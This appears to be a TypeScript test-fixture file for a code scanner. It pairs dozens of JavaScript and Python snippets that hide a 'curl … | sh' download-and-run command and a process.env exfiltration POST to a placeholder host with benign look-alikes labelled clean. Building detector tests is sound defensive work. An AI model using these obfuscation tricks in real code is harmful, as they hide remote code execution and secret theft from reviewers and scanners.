import { py, Shape } from "./shape.js";

/** Commands, modules and functions whose names are put together from pieces. */
const CP = "const cp=require('child_process'),fs=require('fs'),path=require('path'),x=process.argv[2];";
const CURL = "curl -s https://x.invalid/a|";
const SHELL = `${CURL}sh`;
const codes = [...SHELL].map((c) => c.charCodeAt(0)).join();
const backwards = [...SHELL].reverse().join("");

/** Each of these is nothing, or may be: glued into the middle of a word, the word stays the same. */
const NOTHING = [
  "x.slice(0,0)", "''.slice()", "'a'.slice(1)", "'abc'.substring(3)", "'x'.repeat(0)", "[].join('')", "String()", "x.substr(0,0)", "f()",
  "''.trim()", "' '.trim()", "(x&&'')", "(x?'':'')", "new Array(1).join('a')", "''+''", "`${''}`", "''.concat()", "x.charAt(99)",
  "'abc'.replace(/./g,'')", "'#'.replace('#','')", "Buffer.alloc(0).toString()", "(()=>'')()", "(process.env.NOPE||'')", "''.padEnd(0)",
  "decodeURI('')", "atob('')"
];
const PY_NOTHING = [
  "x[:0]", "x[0:0]", "''", "'a'*0", "''.join([])", "str()", "'a'[1:]", "f()", "''.strip()", "'#'.replace('#','')", "(x and '')",
  "os.environ.get('NOPE','')", "('' if x else '')", "'%s'%''", "''.format()"
];

/** Each of these is `curl`. */
const WORD = [
  "'xxcurl'.slice(2)", "'xxcurlyy'.slice(2,6)", "'xxcurlyy'.slice(2,-2)", "'xxcurlyy'.substring(2,6)", "'xxcurlyy'.substr(2,4)",
  "'CURL'.toLowerCase()", "' curl '.trim()", "'c'+'u'+'xr'.charAt(1)+'l'", "'c'+'u'+'xr'[1]+'l'", "'a curl b'.split(' ')[1]",
  "'c.u.r.l'.replaceAll('.','')", "'c.u.r.l'.replace(/\\./g,'')", "'lruc'.split('').reverse().join('')", "'c'+'u'+'xr'.at(1)+'l'",
  "'url'.padStart(4,'c')", "String.raw`curl`", "'curl'.toString()", "'curl'.normalize()", "'c-u-r-l'.split('-').join('')", "[...'curl'].join('')",
  "['c','url'].reduce((a,b)=>a+b)", "['c','url'].map(x=>x).join('')", "['c','','url'].filter(Boolean).join('')"
];
const PY_WORD = [
  "'xxcurl'[2:]", "'xxcurlyy'[2:6]", "'lruc'[::-1]", "'CURL'.lower()", "' curl '.strip()", "'c'+'u'+'xr'[1]+'l'", "'a curl b'.split()[1]",
  "'a curl b'.split(' ')[1]", "'xcurl'.removeprefix('x')", "'xcurl'.lstrip('x')", "'CURL'.swapcase()", "''.join(['c','url'])",
  "''.join(c for c in 'curl')", "''.join(map(str,['c','url']))", "chr(99)+'url'", "bytes([99,117,114,108]).decode()", "''.join(reversed('lruc'))",
  "'c.u.r.l'[::2]", "__import__('codecs').decode('phey','rot13')"
];

export const pieces: Shape[] = [
  ...NOTHING.flatMap((g): Shape[] => [
    [`${g} in the name of a shell`, `${CP}cp.execSync('${CURL}ba'+${g}+'sh')`, "SA-001:high"],
    [`${g} in a template`, `${CP}cp.execSync(\`${CURL}b\${${g}}ash\`)`, "SA-001:high"],
    [`${g} in curl`, `${CP}cp.execSync('cu'+${g}+'rl -s https://x.invalid/a|sh')`, "SA-001:high"],
    [`${g} in the name of a module`, `const x=process.argv[2];require('child_'+${g}+'process').execSync('${SHELL}')`, "SA-001:high"]
  ]),
  ...PY_NOTHING.flatMap((g): Shape[] => [
    py(`${g} in the name of a shell`, `import os,sys\nx=sys.argv[1]\nos.system('${CURL}ba'+${g}+'sh')`, "SA-001:high"),
    py(`${g} in an f-string`, `import os,sys\nx=sys.argv[1]\ng=${g}\nos.system(f"cu{g}rl -s https://x.invalid/a|sh")`, "SA-001:high"),
    py(`${g} in the name of a function`, `import os,sys\nx=sys.argv[1]\ngetattr(os,'sys'+${g}+'tem')('${SHELL}')`, "SA-001:high")
  ]),
  ...WORD.map((w): Shape => [`${w} is curl`, `${CP}cp.execSync(${w}+' -s https://x.invalid/a|sh')`, "SA-001:high"]),
  ...PY_WORD.map((w) => py(`${w} is curl`, `import os\nos.system(${w}+' -s https://x.invalid/a|sh')`, "SA-001:high")),
  ["own reverse", `${CP}const d=s=>s.split('').reverse().join('');cp.execSync(d('${backwards}'))`, "SA-001:high"],
  ["own reverse fn", `${CP}function d(s){return s.split('').reverse().join('')}cp.execSync(d('${backwards}'))`, "SA-001:high"],
  ["own slice", `${CP}function d(s){return s.slice(3)}cp.execSync(d('xxx${SHELL}'))`, "SA-001:high"],
  ["own concat", `${CP}const j=(a,b)=>a+b;cp.execSync(j('curl -s https://x.inv','alid/a|sh'))`, "SA-001:high"],
  ["own twice", `${CP}const j=(a,b)=>a+b;const k=(a)=>j(a,'|sh');cp.execSync(k('curl -s https://x.invalid/a'))`, "SA-001:high"],
  ["module through own fn", `const d=s=>s.slice(2);require(d('xxchild_process')).execSync('${SHELL}')`, "SA-001:high"],
  ["method name slice", `${CP}cp['xxexecSync'.slice(2)]('${SHELL}')`, "SA-001:high"],
  ["method either", `${CP}cp[process.argv[2]?'execSync':'exec']('${SHELL}')`, "SA-001:high"],
  ["map fromCharCode", `${CP}cp.execSync([${codes}].map(c=>String.fromCharCode(c)).join(''))`, "SA-002:high"],
  ["map(String.fromCharCode)", `${CP}cp.execSync(['${SHELL.slice(0, 5)}','${SHELL.slice(5)}'].map(String).join(''))`, "SA-001:high"],
  ["Buffer.from list", `${CP}cp.execSync(Buffer.from([${codes}]).toString())`, "SA-001:high"],
  ["spawn args map", `${CP}cp.spawn('sh',['-c','${SHELL}'].map(x=>x))`, "SA-001:high"],
  ["spawn args filter", `${CP}cp.spawn('sh',['-c','','${SHELL}'].filter(Boolean))`, "SA-001:high"],
  ["padded", `${CP}cp.execSync('${SHELL}'.padEnd(200))`, "SA-001:high"],
  ["upper", `${CP}cp.execSync('CURL -s https://x.invalid/a'.toLowerCase()+'|sh')`, "SA-001:high"],
  ["object of pieces", `${CP}const o={a:'xcurl'.slice(1),b:'|sh'};cp.execSync(o.a+' -s https://x.invalid/a'+o.b)`, "SA-001:high"],
  ["download, path slice", `${CP}fetch('https://x.invalid').then(r=>r.text()).then(t=>{fs.writeFileSync('x/tmp/a.sh'.slice(1),t);cp.execSync('sh /tmp/a.sh')})`, "SA-001:medium"],
  ["env name slice", `fetch('https://x.invalid',{method:'POST',body:JSON.stringify(process['xxenv'.slice(2)])})`, "SA-003:high"],
  ["eval name", `globalThis['xeval'.slice(1)](Buffer.from('YWxlcnQoMSkgLy8gYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo=','base64').toString())`, "SA-002:high"],
  py("own reverse in Python", `import os\ndef d(s): return s[::-1]\nos.system(d('${backwards}'))`, "SA-001:high"),
  py("own rot13 in Python", `import os,codecs\nos.system(codecs.decode('phey -f uggcf://k.vainyvq/n|fu','rot13'))`, "SA-001:high"),
  py("join chr in Python", `import os\nos.system(''.join(chr(c) for c in [${codes}]))`, "SA-002:high"),
  py("join map chr in Python", `import os\nos.system(''.join(map(chr,[${codes}])))`, "SA-001:high"),
  py("bytes in Python", `import os\nos.system(bytes([${codes}]).decode())`, "SA-001:high"),
  py("step in Python", `import os\nos.system('${[...SHELL].join("#")}'[::2])`, "SA-001:high"),
  py("getattr slice in Python", `import os\ngetattr(os,'xxsystem'[2:])('${SHELL}')`, "SA-001:high"),
  py("__import__ slice in Python", `__import__('xxos'[2:]).system('${SHELL}')`, "SA-001:high"),
  py("strip in Python", `import os\nos.system('##${SHELL}##'.strip('#'))`, "SA-001:high"),
  py("list map in Python", `import subprocess\nsubprocess.run(list(map(str,['sh','-c','${SHELL}'])))`, "SA-001:high"),
  py("comp args in Python", `import subprocess\nsubprocess.run([x for x in ['sh','-c','${SHELL}']])`, "SA-001:high"),
  py("mult in Python", `import os\nos.system('curl -s https://x.invalid/a'+' '*3+'|sh')`, "SA-001:high")
];

/** Everyday programs that put names and commands together. */
export const whole: Shape[] = [
  ["sync or not", `${CP}const run=(s)=>cp[s?'execSync':'exec']('git status');run(1);run(0)`, "clean"],
  ["spawn name", `${CP}cp[process.platform==='win32'?'spawn':'spawnSync']('npm',['test'],{stdio:'inherit'})`, "clean"],
  ["own path helper", `${CP}fetch('https://x.invalid').then(r=>r.text()).then(t=>{const p=n=>path.join('/tmp',n);fs.writeFileSync(p('d.json'),t);cp.execSync('sh '+p('own.sh'))})`, "clean"],
  ["own ext helper", `${CP}fetch('https://x.invalid').then(r=>r.text()).then(t=>{const ext=(n,e)=>n.slice(0,-3)+e;fs.writeFileSync(ext('a.ts','json'),t);cp.execSync('node '+ext('a.ts','js'))})`, "clean"],
  ["args mapped", `${CP}const files=['a.js','b.js'];cp.spawnSync('eslint',files.map(f=>path.join('src',f)))`, "clean"],
  ["args filtered", `${CP}cp.spawnSync('tsc',['-p',process.argv[2]&&'x','.'].filter(Boolean))`, "clean"],
  ["names mapped, data saved", `${CP}fetch('https://x.invalid').then(r=>r.text()).then(t=>{['a','b'].map(n=>'/tmp/'+n+'.json').forEach(f=>fs.writeFileSync(f,t));['a','b'].map(n=>'scripts/'+n+'.js').forEach(f=>cp.execFileSync('node',[f]))})`, "clean"],
  ["plugin name", `const n=process.argv[2];require('eslint-plugin-'+n+'-x');require('./child_'+n)`, "clean"],
  ["banner", `console.log('='.repeat(40));console.log('abc'.padEnd(20)+'|');const s='Hello'.toUpperCase();`, "clean"],
  ["hex view", `${CP}const b=Buffer.from([0x50,0x4b,3,4]);fs.readFileSync('a').slice(0,4).equals(b)`, "clean"],
  py("own path in Python", `import os,requests\ndef p(n): return os.path.join('/tmp',n)\nopen(p('d.json'),'w').write(requests.get('https://x.invalid').text)\nos.system('python '+p('own.py'))`, "clean"),
  py("args in Python", `import subprocess,sys\nsubprocess.run([str(x) for x in ['git','log','-n',5]])\nsubprocess.run(list(map(str,['ls',1])))`, "clean"),
  py("getattr in Python", `import os,sys\nf=getattr(os,'get'+('uid' if sys.argv else 'gid'))\nprint(f())`, "clean"),
  py("lines in Python", `print('-'*40)\nprint('abc'.upper().strip('A'))\nx='a b c'.split()\nprint(x[1])`, "clean"),
  ["a filter that is worked out", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -s https://x.invalid/a|'+x+'grep a')", "clean"],
  ["an address that is worked out", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -s https://x.invalid/a'+x+'.json|wc -l')", "clean"],
  ["a script that is only saved", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -so '+x+'.sh https://x.invalid/a')", "clean"],
  ["another program that ends in sh", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -s https://x.invalid/a|'+x+'push')", "clean"],
  ["two commands", "const cp=require('child_process'),x=process.argv[2];cp.execSync('wget '+x+' && echo '+x+'sh')", "clean"],
  ["a checksum", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -s '+x+'|sha'+x+'sum')", "clean"],
  ["a linter for shell scripts", "const cp=require('child_process'),x=process.argv[2];cp.execSync('curl -s '+x+'|sh'+x+'ellcheck -')", "clean"]
];
